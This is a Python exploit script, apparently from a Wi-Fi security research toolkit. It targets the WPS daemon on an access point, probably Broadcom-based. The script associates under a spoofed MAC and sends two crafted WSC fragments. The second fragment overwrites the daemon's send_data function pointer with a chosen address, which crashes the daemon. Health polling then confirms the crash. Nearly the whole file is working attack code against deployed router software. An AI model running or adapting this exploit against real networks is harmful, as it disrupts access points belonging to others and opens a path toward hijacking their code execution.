#!/usr/bin/env python3
"""Force a daemon crash: clean the reassembly state, then point send_data at a
poison address and let the FRAG_ACK call jump there.

Per attempt:
  assoc -> enter_wps (needs WSC_START) -> ensure_clean (sacrificial reset,
  reseeded when the totals were dirty) -> frag A (1398 zeros, MF|LF)
  -> frag B (696 zeros: total_bytes=0xFFFF at +0x27C, send_data=pointer at +0x2B4, MF)

If frag B is processed, its FACK goes through send_data and the daemon dies.
Silence after frag B is *not* proof of that on its own — it can also be a lost
frame, a moved STA slot, or a daemon that was already wedged. So the probe runs
a positive control before the attempt and polls the daemon back up afterwards,
and only reports a crash when the daemon went away and then returned:

  missed        answered again within --grace; nothing happened
  recovered     gap of at least --grace before it answered; crash consistent
  unresponsive  never answered inside --recover-window; inconclusive

Exit status is 0 only for `recovered`.
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from probe_dump import Reader  # noqa: E402
from wifit3_wpsplinter import _u32, _wsc  # noqa: E402
import probe_health  # noqa: E402

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving  # noqa: E402
from wifit3.campaigns.probe.broadcom_wps import enter_wps, next_event  # noqa: E402
from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.dot11 import str_to_mac  # noqa: E402
from wifit3.dot11.wsc import messages as M  # noqa: E402
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_REGISTRAR, wps_assoc_ie  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402

FRAG_MAX = 1398
FRAG_B_START = 14 + FRAG_MAX
SEND_DATA_OFF = 0x838
FRAG_B_LEN = SEND_DATA_OFF + 4 - FRAG_B_START


def describe(ev) -> str:
    if ev is None:
        return "silence"
    if getattr(ev, "leave_frame", 0):
        return f"deauth reason {ev.leave_reason}"
    if ev.eap is not None:
        return f"id={ev.eap.eap_id} code={ev.eap.eap_code} op=0x{ev.eap.wsc_opcode:02x}"
    return "event"


async def fack(transport, wait):
    deadline = time.monotonic() + wait
    while (rem := deadline - time.monotonic()) > 0:
        ev = await next_event(transport, min(0.5, rem))
        if ev is None:
            continue
        if getattr(ev, "leave_frame", 0):
            return None
        if ev.eap is not None and ev.eap.wsc_opcode == M.WSC_FRAG_ACK:
            return ev
    return None


def make_health(assoc, transport, send, wait) -> probe_health.WpsHealth:
    async def open_session():
        _ident, wsc, early = await enter_wps(transport, send)
        return None if (early is not None or wsc is None) else wsc

    return probe_health.WpsHealth(
        lambda: assoc.associate(attempts=2),
        open_session,
        send,
        lambda w: fack(transport, w),
        wait=wait,
        build_cap=lambda sid: _wsc(sid, b"\x00" * 12, declared=0x800, mf=True),
    )


async def run(args) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter")
        return 1
    iface = ifaces[0]
    try:
        if not await iface.connect():
            print("[-] adapter connect failed")
            return 1
    except Exception as exc:
        print(f"[-] adapter connect failed: {exc}")
        return 1

    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid, channel=args.channel, wps=True)
    bssid = str_to_mac(ap.bssid)
    await iface.set_channel(ap.channel)
    fake = await iface.set_fake_mac(args.mac or None, bssid)
    if fake is None:
        print("[-] adapter cannot active-monitor")
        return 1
    our_mac = str_to_mac(fake)
    transport = WlanTransport(iface, bssid, our_mac)
    assoc = Association(iface, ap.bssid, ap.ssid or "", ap.channel, our_mac=our_mac,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_REGISTRAR, False),
                        auth_timeout=0.6, assoc_timeout=0.8)
    assoc.start()
    transport.start()

    async def send(payload: bytes) -> None:
        await transport.send_no_wait(M.build_data_frame(bssid, our_mac, bssid, payload))

    health = make_health(assoc, transport, send, args.wait)

    try:
        control = await health.check()
        if not control:
            print(f"[-] pre-flight failed: {control.detail}; not sending the poison frame")
            return 1
        print(f"[*] pre-flight: {control.detail}")
        if args.preflight_wait:
            # The health check opens its own WPS session and keeps the target's
            # single STA slot. The poison attempt needs a fresh WSC_START, so
            # let the slot expire first.
            print(f"[*] pre-flight session holds the STA slot; waiting "
                  f"{args.preflight_wait:.0f}s")
            await asyncio.sleep(args.preflight_wait)

        for attempt in range(1, args.attempts + 1):
            print(f"[*] attempt {attempt}")
            if not await assoc.associate(attempts=2):
                print("[-] assoc failed")
                await asyncio.sleep(3)
                continue
            ident, wsc, early = await enter_wps(transport, send)
            if early is not None or wsc is None:
                print(f"[-] session not open (id={ident} start={wsc}); waiting")
                await asyncio.sleep(3)
                continue

            reader = Reader(transport, send, args.wait, print, session_id=wsc)

            async def resession() -> bool:
                if not await assoc.associate(attempts=2):
                    return False
                _ident, new_wsc, early = await enter_wps(transport, send)
                if early is not None or new_wsc is None:
                    return False
                reader.session_started(new_wsc)
                return True

            if not await reader.ensure_clean(resession):
                print("[-] could not reach a clean session")
                await asyncio.sleep(3)
                continue

            frag_b = bytearray(FRAG_B_LEN)
            frag_b[0x800 - FRAG_B_START:0x804 - FRAG_B_START] = _u32(0xFFFF)
            frag_b[SEND_DATA_OFF - FRAG_B_START:SEND_DATA_OFF - FRAG_B_START + 4] = _u32(args.pointer)

            transport.drain()
            await send(_wsc(reader.bump(), bytes(FRAG_MAX), declared=0xFFFF, mf=True))
            ev = await reader.fack()
            print(f"[*] frag A: {describe(ev)}")
            if ev is None:
                await asyncio.sleep(3)
                continue
            transport.drain()
            await send(_wsc(reader.bump(), bytes(frag_b), mf=True))
            ev = await reader.fack()
            print(f"[=] after frag B: {describe(ev)}")
            if ev is not None:
                print("[-] daemon answered; copy missed send_data (state not clean)")
                continue

            print("[*] silence after frag B — polling the daemon back up")
            gap = await health.wait_for_recovery(window=args.recover_window,
                                                 poll=args.poll,
                                                 baseline=control.elapsed)
            verdict = probe_health.classify(gap, args.grace)
            if verdict == probe_health.RECOVERED:
                print(f"[+] {verdict}: daemon was gone for {gap:.1f}s and came back — "
                      f"send_data jumped")
                return 0
            if verdict == probe_health.MISSED:
                print(f"[-] {verdict}: daemon answered again after {gap:.1f}s "
                      f"(under the {args.grace:.1f}s grace); frame was lost, not a crash")
                continue
            print(f"[-] {verdict}: no answer within {args.recover_window:.0f}s; "
                  f"inconclusive, check the AP by hand before retrying")
            return 1

        print("[-] attempts exhausted")
        return 1
    finally:
        try:
            await iface.send_no_wait(build_client_leaving(bssid, our_mac))
        finally:
            transport.stop()
            assoc.stop()
            try:
                await iface.clear_fake_mac()
            except Exception:
                pass
            try:
                await iface.close()
            except Exception:
                pass


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("bssid")
    parser.add_argument("--ssid", default="")
    parser.add_argument("--channel", type=int, default=6)
    parser.add_argument("--mac", default="")
    parser.add_argument("--pointer", type=lambda s: int(s, 0), default=0x41414141)
    parser.add_argument("--attempts", type=int, default=8)
    parser.add_argument("--preflight-wait", type=float, default=150.0,
                        help="seconds to let the pre-flight health session release "
                             "the target's single STA slot before the poison attempt")
    parser.add_argument("--wait", type=float, default=5.0)
    parser.add_argument("--grace", type=float, default=probe_health.DEFAULT_GRACE,
                        help="silence shorter than this is a lost frame, not a crash")
    parser.add_argument("--recover-window", type=float, default=probe_health.DEFAULT_WINDOW,
                        help="how long to poll for the daemon to come back")
    parser.add_argument("--poll", type=float, default=probe_health.DEFAULT_POLL,
                        help="seconds between recovery polls")
    args = parser.parse_args()
    logging.basicConfig(level=logging.WARNING, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
